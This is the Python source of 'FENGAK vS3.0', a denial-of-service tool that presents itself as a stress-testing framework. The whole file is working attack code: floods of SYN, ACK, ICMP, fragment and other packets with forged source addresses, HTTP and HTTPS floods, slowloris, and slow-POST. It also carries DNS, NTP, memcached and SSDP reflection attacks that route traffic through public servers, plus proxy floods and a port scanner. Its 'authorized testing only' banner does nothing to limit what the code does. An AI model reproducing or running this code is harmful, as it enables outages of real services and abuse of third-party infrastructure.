import sys
import os
import time
import socket
import random
import threading
import json
import ssl
import struct
import base64
import hashlib
from datetime import datetime
from socket import gethostbyname
from queue import Queue, Empty

try:
    from scapy.all import IP, TCP, ICMP, UDP, send, sr1, Raw, RandShort
    SCAPY_AVAILABLE = True
except ImportError:
    SCAPY_AVAILABLE = False

class C:
    R = "\033[0m"; B = "\033[1m"; D = "\033[2m"
    RED = "\033[91m"; GRN = "\033[92m"; YEL = "\033[93m"
    BLU = "\033[94m"; MAG = "\033[95m"; CYN = "\033[96m"; WHT = "\033[97m"

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 14; Pixel 8) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36",
]

PATHS = ["/", "/index.php", "/api", "/login", "/admin", "/wp-admin", "/.env", "/config.php",
         "/search?q=", "/?id=1", "/cgi-bin/", "/xmlrpc.php", "/vendor/", "/.git/config"]

class Stats:
    def __init__(self):
        self.sent = 0; self.bytes = 0; self.start = None
        self.lock = threading.Lock(); self.running = False
        self.limit = None; self.peak = 0; self.errors = 0; self.socks = 0

    def inc(self, count=1, size=0):
        with self.lock:
            self.sent += count; self.bytes += size

    def get_sent(self):
        with self.lock: return self.sent

    def get_bytes(self):
        with self.lock: return self.bytes

    def elapsed(self):
        return time.time() - self.start if self.start else 0

    def qps(self):
        e = self.elapsed()
        if e > 1:
            q = self.get_sent() / e
            if q > self.peak: self.peak = q
            return q
        return 0

    def bw(self):
        e = self.elapsed()
        return self.get_bytes() / e / 1024 / 1024 if e > 1 else 0

    def check(self):
        if self.limit and self.elapsed() >= self.limit:
            self.running = False
            return False
        return True

stats = Stats()

def fmt_bytes(n):
    if n < 1024: return f"{n} B"
    if n < 1024**2: return f"{n/1024:.2f} KB"
    if n < 1024**3: return f"{n/1024**2:.2f} MB"
    return f"{n/1024**3:.2f} GB"

def fmt_num(n):
    if n >= 1_000_000: return f"{n/1_000_000:.1f}M"
    if n >= 1000: return f"{n/1000:.1f}K"
    return str(int(n))

def banner():
    os.system("clear")
    print(f"""{C.CYN}{C.B}
  ╔══════════════════════════════════════════════════╗
  ║  {C.MAG}F E N G A K   v S 3 . 0{C.CYN}                        ║
  ║  {C.D}Multi-Vector Stress Testing Framework{C.CYN}              ║
  ╠══════════════════════════════════════════════════╣
  ║  {C.D}Author :{C.WHT} FengPwner{C.CYN}                             ║
  ║  {C.D}GitHub :{C.WHT} github.com/FengPwner{C.CYN}                   ║
  ║  {C.D}AtomGit:{C.WHT} atomgit.com/FengPwner{C.CYN}                  ║
  ║  {C.D}CSDN   :{C.WHT} blog.csdn.net/2302_76189356{C.CYN}            ║
  ╠══════════════════════════════════════════════════╣
  ║  {C.RED}⚠  FOR AUTHORIZED TESTING ONLY  ⚠{C.CYN}                 ║
  ╚══════════════════════════════════════════════════╝{C.R}
""")

def panel(title, lines, col=C.CYN):
    w = 48
    print(f"{col}┌{'─'*w}┐{C.R}")
    print(f"{col}│{C.R} {C.B}{title.center(w)}{C.R} {col}│{C.R}")
    print(f"{col}├{'─'*w}┤{C.R}")
    for l in lines:
        print(f"{col}│{C.R} {l.ljust(w)} {col}│{C.R}")
    print(f"{col}└{'─'*w}┘{C.R}")

def status_bar(ip, port, mode):
    e = stats.elapsed()
    m, s = int(e // 60), int(e % 60)
    print(
        f"\r{C.CYN}{ip}:{port} {mode.upper():<9}{C.R} "
        f"{C.YEL}{m:02d}:{s:02d}{C.R}  "
        f"{C.GRN}{fmt_num(stats.get_sent()):>6} pkt  "
        f"{fmt_num(stats.qps()):>5} qps  "
        f"{stats.bw():.1f}MB/s  "
        f"{C.MAG}sock:{stats.socks}{C.R}\033[K",
        end="", flush=True
    )

def verify(ip, port, iv=10):
    while stats.running:
        st, det, lat = "UNKNOWN", "", 0
        if SCAPY_AVAILABLE:
            try:
                sp = random.randint(1024, 65535)
                t0 = time.time()
                r = sr1(IP(dst=ip)/TCP(dport=port, sport=sp, flags="S"), timeout=3, verbose=False)
                lat = (time.time() - t0) * 1000
                if r is None: st, det = "NO_REPLY", "filtered"
                elif r.haslayer(TCP):
                    fl = r[TCP].flags
                    if fl & 0x12: st, det = "OPEN", "SYN+ACK"
                    elif fl & 0x14: st, det = "CLOSED", "RST"
                    else: st, det = "REPLIED", f"flags={fl}"
                elif r.haslayer(ICMP):
                    st, det = ("UNREACHABLE", "ICMP unreach") if r[ICMP].type == 3 else ("ICMP", f"type={r[ICMP].type}")
                else: st, det = "REPLIED", r.summary()
            except Exception as ex: st, det = "ERROR", str(ex)
        else:
            try:
                sk = socket.socket(); sk.settimeout(3); t0 = time.time()
                sk.connect((ip, port)); lat = (time.time() - t0) * 1000
                st, det = "OPEN", "TCP connected"; sk.close()
            except ConnectionRefusedError: st, det = "CLOSED", "refused"
            except socket.timeout: st, det = "TIMEOUT", "no response"
            except OSError as ex: st, det = "ERROR", str(ex)
        c = {"OPEN": C.GRN, "CLOSED": C.YEL, "UNREACHABLE": C.RED, "TIMEOUT": C.YEL,
             "NO_REPLY": C.YEL, "ERROR": C.RED, "REPLIED": C.CYN, "ICMP": C.MAG}.get(st, C.WHT)
        print(f"\n{c}[{datetime.now():%H:%M:%S}] {ip}:{port} → {st} ({det}) [{lat:.0f}ms]{C.R}")
        time.sleep(iv)

def rand_ip():
    return f"{random.randint(1,254)}.{random.randint(0,254)}.{random.randint(0,254)}.{random.randint(1,254)}"

def udp_flood(ip, port, size):
    while stats.running:
        try:
            sk = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
            d = os.urandom(size); sk.sendto(d, (ip, port))
            stats.inc(1, len(d)); sk.close()
        except Exception: stats.errors += 1
        if not stats.check(): break

def tcp_flood(ip, port, size):
    while stats.running:
        try:
            sk = socket.socket(); sk.settimeout(1); sk.connect((ip, port))
            d = os.urandom(size); sk.sendall(d)
            stats.inc(1, len(d)); sk.close()
        except Exception: stats.errors += 1
        if not stats.check(): break

def syn_flood(ip, port, size):
    if not SCAPY_AVAILABLE: return
    while stats.running:
        try:
            p = IP(src=rand_ip(), dst=ip)/TCP(sport=RandShort(), dport=port, flags="S")/Raw(load=os.urandom(size))
            send(p, verbose=False); stats.inc(1, size)
        except Exception: stats.errors += 1
        if not stats.check(): break

def ack_flood(ip, port, size):
    if not SCAPY_AVAILABLE: return
    while stats.running:
        try:
            p = IP(src=rand_ip(), dst=ip)/TCP(sport=RandShort(), dport=port, flags="A")/Raw(load=os.urandom(size))
            send(p, verbose=False); stats.inc(1, size)
        except Exception: stats.errors += 1
        if not stats.check(): break

def rst_flood(ip, port, size):
    if not SCAPY_AVAILABLE: return
    while stats.running:
        try:
            p = IP(src=rand_ip(), dst=ip)/TCP(sport=RandShort(), dport=port, flags="R")/Raw(load=os.urandom(size))
            send(p, verbose=False); stats.inc(1, size)
        except Exception: stats.errors += 1
        if not stats.check(): break

def fin_flood(ip, port, size):
    if not SCAPY_AVAILABLE: return
    while stats.running:
        try:
            p = IP(src=rand_ip(), dst=ip)/TCP(sport=RandShort(), dport=port, flags="F")/Raw(load=os.urandom(size))
            send(p, verbose=False); stats.inc(1, size)
        except Exception: stats.errors += 1
        if not stats.check(): break

def xmas_flood(ip, port, size):
    if not SCAPY_AVAILABLE: return
    while stats.running:
        try:
            p = IP(src=rand_ip(), dst=ip)/TCP(sport=RandShort(), dport=port, flags="FPU")/Raw(load=os.urandom(size))
            send(p, verbose=False); stats.inc(1, size)
        except Exception: stats.errors += 1
        if not stats.check(): break

def icmp_flood(ip, port, size):
    if not SCAPY_AVAILABLE: return
    while stats.running:
        try:
            p = IP(src=rand_ip(), dst=ip)/ICMP()/Raw(load=os.urandom(size))
            send(p, verbose=False); stats.inc(1, size)
        except Exception: stats.errors += 1
        if not stats.check(): break

def frag_flood(ip, port, size):
    if not SCAPY_AVAILABLE: return
    while stats.running:
        try:
            p = IP(src=rand_ip(), dst=ip, flags="MF", frag=random.randint(1,800))/UDP(dport=port)/Raw(load=os.urandom(size))
            send(p, verbose=False); stats.inc(1, size)
        except Exception: stats.errors += 1
        if not stats.check(): break

def http_flood(ip, port, size):
    while stats.running:
        try:
            sk = socket.socket(); sk.settimeout(2); sk.connect((ip, port))
            req = (f"GET {random.choice(PATHS)} HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: {random.choice(USER_AGENTS)}\r\n"
                   f"Accept: */*\r\nAccept-Language: en-US,en;q=0.5\r\nAccept-Encoding: gzip, deflate\r\n"
                   f"X-Forwarded-For: {rand_ip()}\r\nConnection: keep-alive\r\n\r\n")
            sk.send(req.encode()); stats.inc(1, len(req)); sk.close()
        except Exception: stats.errors += 1
        if not stats.check(): break

def https_flood(ip, port, size):
    while stats.running:
        try:
            ctx = ssl._create_unverified_context()
            sk = ctx.wrap_socket(socket.socket(), server_hostname=ip)
            sk.settimeout(3); sk.connect((ip, port))
            req = (f"GET {random.choice(PATHS)} HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: {random.choice(USER_AGENTS)}\r\n"
                   f"Accept: */*\r\nConnection: keep-alive\r\n\r\n")
            sk.send(req.encode()); stats.inc(1, len(req)); sk.close()
        except Exception: stats.errors += 1
        if not stats.check(): break

def post_flood(ip, port, size):
    while stats.running:
        try:
            sk = socket.socket(); sk.settimeout(2); sk.connect((ip, port))
            body = os.urandom(random.randint(64, 1024)).hex()
            req = (f"POST {random.choice(PATHS)} HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: {random.choice(USER_AGENTS)}\r\n"
                   f"Content-Type: application/x-www-form-urlencoded\r\nContent-Length: {len(body)}\r\n"
                   f"Connection: keep-alive\r\n\r\n{body}")
            sk.send(req.encode()); stats.inc(1, len(req)); sk.close()
        except Exception: stats.errors += 1
        if not stats.check(): break

def slowloris(ip, port, size):
    socks = []
    while stats.running:
        try:
            while len(socks) < 200 and stats.running:
                sk = socket.socket(); sk.settimeout(4)
                sk.connect((ip, port))
                sk.send(f"GET / HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: {random.choice(USER_AGENTS)}\r\n".encode())
                socks.append(sk); stats.socks = len(socks)
            for sk in socks[:]:
                try:
                    sk.send(f"X-{random.randint(1,9999)}: {os.urandom(4).hex()}\r\n".encode())
                    stats.inc(1, 20)
                except Exception:
                    socks.remove(sk); stats.socks = len(socks)
            time.sleep(10)
        except Exception:
            stats.errors += 1
        if not stats.check(): break
    for sk in socks:
        try: sk.close()
        except Exception: pass

def slowpost(ip, port, size):
    socks = []
    while stats.running:
        try:
            while len(socks) < 150 and stats.running:
                sk = socket.socket(); sk.settimeout(4)
                sk.connect((ip, port))
                sk.send(f"POST / HTTP/1.1\r\nHost: {ip}\r\nContent-Length: 100000\r\nConnection: keep-alive\r\n\r\n".encode())
                socks.append(sk); stats.socks = len(socks)
            for sk in socks[:]:
                try:
                    sk.send(b"x")
                    stats.inc(1, 1)
                except Exception:
                    socks.remove(sk); stats.socks = len(socks)
            time.sleep(8)
        except Exception:
            stats.errors += 1
        if not stats.check(): break
    for sk in socks:
        try: sk.close()
        except Exception: pass

def dns_amp(ip, port, size):
    if not SCAPY_AVAILABLE: return
    servers = ["8.8.8.8", "8.8.4.4", "1.1.1.1", "208.67.222.222", "9.9.9.9"]
    while stats.running:
        try:
            q = f"{os.urandom(4).hex()}.com"
            payload = struct.pack(">HHHHHH", random.randint(1,65535), 0x0100, 1, 0, 0, 0)
            for part in q.split("."):
                payload += bytes([len(part)]) + part.encode()
            payload += b"\x00\x00\x01\x00\x01"
            p = IP(src=rand_ip(), dst=random.choice(servers))/UDP(sport=RandShort(), dport=53)/Raw(load=payload)
            send(p, verbose=False); stats.inc(1, len(payload))
        except Exception: stats.errors += 1
        if not stats.check(): break

def ntp_amp(ip, port, size):
    if not SCAPY_AVAILABLE: return
    servers = ["129.6.15.28", "129.6.15.29", "132.163.4.101", "132.163.4.102", "216.239.35.0"]
    payload = b"\x17\x00\x03\x2a" + b"\x00" * 44
    while stats.running:
        try:
            p = IP(src=rand_ip(), dst=random.choice(servers))/UDP(sport=RandShort(), dport=123)/Raw(load=payload)
            send(p, verbose=False); stats.inc(1, len(payload))
        except Exception: stats.errors += 1
        if not stats.check(): break

def memcached_amp(ip, port, size):
    if not SCAPY_AVAILABLE: return
    targets = ["1.1.1.1", "2.2.2.2", "8.8.8.8", "9.9.9.9"]
    payload = b"\x00\x01\x00\x00\x00\x01\x00\x00stats\r\n"
    while stats.running:
        try:
            p = IP(src=rand_ip(), dst=random.choice(targets))/UDP(sport=RandShort(), dport=11211)/Raw(load=payload)
            send(p, verbose=False); stats.inc(1, size)
        except Exception: stats.errors += 1
        if not stats.check(): break

def ssdp_amp(ip, port, size):
    if not SCAPY_AVAILABLE: return
    targets = ["239.255.255.250", "239.255.255.250"]
    payload = ("M-SEARCH * HTTP/1.1\r\nHOST: 239.255.255.250:1900\r\n"
               "MAN: \"ssdp:discover\"\r\nMX: 2\r\nST: ssdp:all\r\n\r\n").encode()
    while stats.running:
        try:
            p = IP(src=rand_ip(), dst=random.choice(targets))/UDP(sport=RandShort(), dport=1900)/Raw(load=payload)
            send(p, verbose=False); stats.inc(1, len(payload))
        except Exception: stats.errors += 1
        if not stats.check(): break

def chargen_amp(ip, port, size):
    if not SCAPY_AVAILABLE: return
    while stats.running:
        try:
            p = IP(src=rand_ip(), dst=ip)/UDP(sport=RandShort(), dport=19)/Raw(load=b"\x00"*100)
            send(p, verbose=False); stats.inc(1, 100)
        except Exception: stats.errors += 1
        if not stats.check(): break

def proxy_flood(ip, port, size, proxies):
    while stats.running:
        try:
            ph, pp = random.choice(proxies).split(":")
            sk = socket.socket(); sk.settimeout(3); sk.connect((ph, int(pp)))
            sk.send(f"CONNECT {ip}:{port} HTTP/1.1\r\nHost: {ip}:{port}\r\n\r\n".encode())
            if b"200" in sk.recv(1024):
                d = os.urandom(size); sk.send(d); stats.inc(1, len(d))
            sk.close()
        except Exception: stats.errors += 1
        if not stats.check(): break

def socks_flood(ip, port, size, proxies):
    while stats.running:
        try:
            ph, pp = random.choice(proxies).split(":")
            sk = socket.socket(); sk.settimeout(3); sk.connect((ph, int(pp)))
            sk.send(b"\x05\x01\x00")
            if sk.recv(2) == b"\x05\x00":
                sk.send(b"\x05\x01\x00\x01" + socket.inet_aton(ip) + struct.pack(">H", port))
                if sk.recv(10)[1] == 0:
                    sk.send(os.urandom(size)); stats.inc(1, size)
            sk.close()
        except Exception: stats.errors += 1
        if not stats.check(): break

def method_flood(ip, port, size):
    methods = ["GET", "POST", "PUT", "DELETE", "PATCH", "OPTIONS", "HEAD", "TRACE", "CONNECT"]
    while stats.running:
        try:
            sk = socket.socket(); sk.settimeout(2); sk.connect((ip, port))
            req = (f"{random.choice(methods)} {random.choice(PATHS)} HTTP/1.1\r\nHost: {ip}\r\n"
                   f"User-Agent: {random.choice(USER_AGENTS)}\r\nConnection: close\r\n\r\n")
            sk.send(req.encode()); stats.inc(1, len(req)); sk.close()
        except Exception: stats.errors += 1
        if not stats.check(): break

def range_flood(ip, port, size):
    while stats.running:
        try:
            sk = socket.socket(); sk.settimeout(2); sk.connect((ip, port))
            req = (f"GET / HTTP/1.1\r\nHost: {ip}\r\nUser-Agent: {random.choice(USER_AGENTS)}\r\n"
                   f"Range: bytes=0-{random.randint(1000,99999)}\r\nConnection: keep-alive\r\n\r\n")
            sk.send(req.encode()); stats.inc(1, len(req)); sk.close()
        except Exception: stats.errors += 1
        if not stats.check(): break

def cache_flood(ip, port, size):
    while stats.running:
        try:
            sk = socket.socket(); sk.settimeout(2); sk.connect((ip, port))
            req = (f"GET /{os.urandom(8).hex()} HTTP/1.1\r\nHost: {ip}\r\n"
                   f"User-Agent: {random.choice(USER_AGENTS)}\r\n"
                   f"Cache-Control: no-cache\r\nX-Forwarded-For: {rand_ip()}\r\n"
                   f"Connection: keep-alive\r\n\r\n")
            sk.send(req.encode()); stats.inc(1, len(req)); sk.close()
        except Exception: stats.errors += 1
        if not stats.check(): break

def mixed_flood(ip, port, size):
    fns = [udp_flood, tcp_flood, http_flood, syn_flood, icmp_flood, ack_flood, rst_flood, fin_flood, xmas_flood]
    while stats.running:
        random.choice(fns)(ip, port, size)
        if not stats.check(): break

def save_log(entry):
    try:
        with open("attack_log.jsonl", "a") as f:
            f.write(json.dumps(entry) + "\n")
    except Exception: pass

def scan(ip, ports, to=1):
    out = []
    for p in ports:
        try:
            sk = socket.socket(); sk.settimeout(to)
            out.append((p, "OPEN" if sk.connect_ex((ip, p)) == 0 else "CLOSED")); sk.close()
        except Exception: out.append((p, "ERROR"))
    return out

def monitor(ip, port, mode):
    while stats.running:
        status_bar(ip, port, mode)
        time.sleep(1)

def run(ip, port, mode, size, threads, proxies=None, dur=None):
    stats.running = True; stats.start = time.time(); stats.limit = dur
    stats.peak = 0; stats.errors = 0; stats.socks = 0

    fns = {"udp": udp_flood, "tcp": tcp_flood, "syn": syn_flood, "ack": ack_flood,
           "rst": rst_flood, "fin": fin_flood, "xmas": xmas_flood, "icmp": icmp_flood,
           "frag": frag_flood, "http": http_flood, "https": https_flood, "post": post_flood,
           "slowloris": slowloris, "slowpost": slowpost, "dns": dns_amp, "ntp": ntp_amp,
           "memcached": memcached_amp, "ssdp": ssdp_amp, "chargen": chargen_amp,
           "proxy": proxy_flood, "socks": socks_flood, "method": method_flood,
           "range": range_flood, "cache": cache_flood, "mixed": mixed_flood}
    fn = fns.get(mode)
    if not fn:
        print(f"{C.RED}[-] Unknown mode: {mode}{C.R}"); return
    if mode in ("proxy", "socks") and not proxies:
        print(f"{C.RED}[-] Mode {mode} needs proxy list.{C.R}"); return

    threading.Thread(target=monitor, args=(ip, port, mode), daemon=True).start()
    threading.Thread(target=verify, args=(ip, port, 10), daemon=True).start()

    pool = []
    for _ in range(threads):
        args = (ip, port, size, proxies) if mode in ("proxy", "socks") else (ip, port, size)
        t = threading.Thread(target=fn, args=args, daemon=True)
        t.start(); pool.append(t)

    try:
        while stats.running:
            if not stats.check():
                print(f"\n{C.YEL}[!] Duration limit reached ({dur}s).{C.R}"); break
            time.sleep(0.5)
    except KeyboardInterrupt:
        print(f"\n{C.YEL}[!] Interrupted.{C.R}")

    stats.running = False
    for t in pool: t.join(timeout=2)

    e = stats.elapsed(); sent = stats.get_sent()
    save_log({"time": datetime.now().isoformat(), "target": f"{ip}:{port}", "mode": mode,
              "threads": threads, "sent": sent, "bytes": stats.get_bytes(),
              "elapsed": e, "errors": stats.errors, "peak_qps": stats.peak})

    w = 48
    print(f"\n{C.GRN}╔{'═'*w}╗{C.R}")
    print(f"{C.GRN}║{C.R} {C.B}{'SUMMARY'.center(w)}{C.R} {C.GRN}║{C.R}")
    print(f"{C.GRN}╠{'═'*w}╣{C.R}")
    for k, v in [("Target", f"{ip}:{port}"), ("Mode", mode.upper()), ("Threads", threads),
                 ("Packets", fmt_num(sent)), ("Data", fmt_bytes(stats.get_bytes())),
                 ("Duration", f"{e:.1f}s"), ("Peak QPS", fmt_num(stats.peak)),
                 ("Errors", stats.errors)]:
        print(f"{C.GRN}║{C.R} {k:<10}{C.D}:{C.R} {v:<{w-13}} {C.GRN}║{C.R}")
    print(f"{C.GRN}╚{'═'*w}╝{C.R}")

def prompt_err(edit=True):
    while True:
        opts = "(y) menu / (n) exit / (e) edit" if edit else "(y) menu / (n) exit"
        ch = input(f"{C.YEL}[?] {opts}: {C.R}").strip().lower()
        if ch == 'y': return 'y'
        if ch == 'n':
            print(f"{C.GRN}[*] Goodbye!{C.R}"); sys.exit(0)
        if ch == 'e' and edit: return 'e'
        print(f"{C.RED}[-] Invalid choice.{C.R}")

def load_proxies(path):
    out = []
    try:
        with open(path) as f:
            for line in f:
                line = line.strip()
                if line and ":" in line: out.append(line)
    except FileNotFoundError: print(f"{C.RED}[-] File not found: {path}{C.R}")
    return out

def validate_proxies(lst, to=2):
    ok = []
    print(f"{C.CYN}[*] Validating {len(lst)} proxies...{C.R}")
    def check(p):
        try:
            h, pt = p.split(":"); sk = socket.socket(); sk.settimeout(to)
            if sk.connect_ex((h, int(pt))) == 0: ok.append(p)
            sk.close()
        except Exception: pass
    ts = [threading.Thread(target=check, args=(p,)) for p in lst]
    for t in ts: t.start()
    for t in ts: t.join()
    print(f"{C.GRN}[+] {len(ok)}/{len(lst)} alive.{C.R}")
    return ok

MODES = ["udp", "tcp", "syn", "ack", "rst", "fin", "xmas", "icmp", "frag",
         "http", "https", "post", "slowloris", "slowpost", "dns", "ntp",
         "memcached", "ssdp", "chargen", "proxy", "socks", "method", "range",
         "cache", "mixed"]

def main():
    while True:
        banner()
        print()
        panel("SYSTEM", [
            f"Platform : {sys.platform}",
            f"Python   : {sys.version.split()[0]}",
            f"PID      : {os.getpid()}",
            f"Scapy    : {'YES' if SCAPY_AVAILABLE else 'NO'}",
            f"Modes    : {len(MODES)}",
        ])
        print()
        try:
            while True:
                t = input(f"{C.BLU}[1/5] Target IP / Domain: {C.R}").strip()
                if t.lower() == 'exit': print(f"{C.GRN}[*] Goodbye!{C.R}"); sys.exit(0)
                try:
                    ip = gethostbyname(t)
                    print(f"{C.GRN}      → {ip}{C.R}\n"); break
                except socket.gaierror:
                    print(f"{C.RED}      → Cannot resolve.{C.R}\n")
                    if prompt_err() == 'e': continue
                    break

            while True:
                pi = input(f"{C.BLU}[2/5] Port (1-65535): {C.R}").strip()
                if pi.lower() == 'exit': print(f"{C.GRN}[*] Goodbye!{C.R}"); sys.exit(0)
                try:
                    port = int(pi)
                    if not 1 <= port <= 65535: raise ValueError
                    print(f"{C.GRN}      → {port}{C.R}\n"); break
                except ValueError:
                    print(f"{C.RED}      → Invalid port.{C.R}\n")
                    if prompt_err() == 'e': continue
                    break

            if input(f"{C.BLU}[?] Quick port scan? (y/n): {C.R}").strip().lower() == 'y':
                print(f"{C.CYN}[*] Scanning...{C.R}\n")
                panel("PORT SCAN", [f"{p:<8} {s}" for p, s in scan(ip, [21,22,23,25,53,80,110,143,443,465,587,993,995,3306,3389,5432,6379,8080,8443,27017])], C.MAG)
                print()

            while True:
                print(f"{C.D}{' '.join(MODES)}{C.R}")
                m = input(f"{C.BLU}[3/5] Attack mode: {C.R}").strip().lower()
                if m == 'exit': print(f"{C.GRN}[*] Goodbye!{C.R}"); sys.exit(0)
                if m in MODES:
                    print(f"{C.GRN}      → {m}{C.R}\n"); break
                print(f"{C.RED}      → Invalid mode.{C.R}\n")
                if prompt_err() == 'e': continue
                break

            proxies = None
            if m in ("proxy", "socks"):
                pf = input(f"{C.BLU}[+] Proxy file: {C.R}").strip()
                proxies = load_proxies(pf)
                if proxies and input(f"{C.BLU}[?] Validate? (y/n): {C.R}").strip().lower() == 'y':
                    proxies = validate_proxies(proxies)
                if not proxies:
                    print(f"{C.RED}      → No proxies, fallback tcp.{C.R}\n"); m = "tcp"

            while True:
                ti = input(f"{C.BLU}[4/5] Threads (1-10000): {C.R}").strip()
                if ti.lower() == 'exit': print(f"{C.GRN}[*] Goodbye!{C.R}"); sys.exit(0)
                try:
                    th = int(ti)
                    if not 1 <= th <= 10000: raise ValueError
                    print(f"{C.GRN}      → {th}{C.R}\n"); break
                except ValueError:
                    print(f"{C.RED}      → Invalid.{C.R}\n")
                    if prompt_err() == 'e': continue
                    break

            while True:
                di = input(f"{C.BLU}[5/5] Duration (0=unlimited): {C.R}").strip()
                try:
                    dur = int(di)
                    if dur < 0: raise ValueError
                    print(f"{C.GRN}      → {'unlimited' if dur == 0 else f'{dur}s'}{C.R}\n"); break
                except ValueError: print(f"{C.RED}      → Invalid.{C.R}\n")

            os.system("clear")
            print(f"{C.CYN}[*] Starting... Ctrl+C to stop.{C.R}")
            print(f"{C.YEL}[*] Verify every 10s.{C.R}\n")
            run(ip, port, m, 64, th, proxies, dur if dur > 0 else None)
            print()
            prompt_err(edit=False)
        except Exception as ex:
            print(f"{C.RED}[!] {ex}{C.R}"); time.sleep(2)

if __name__ == "__main__":
    main()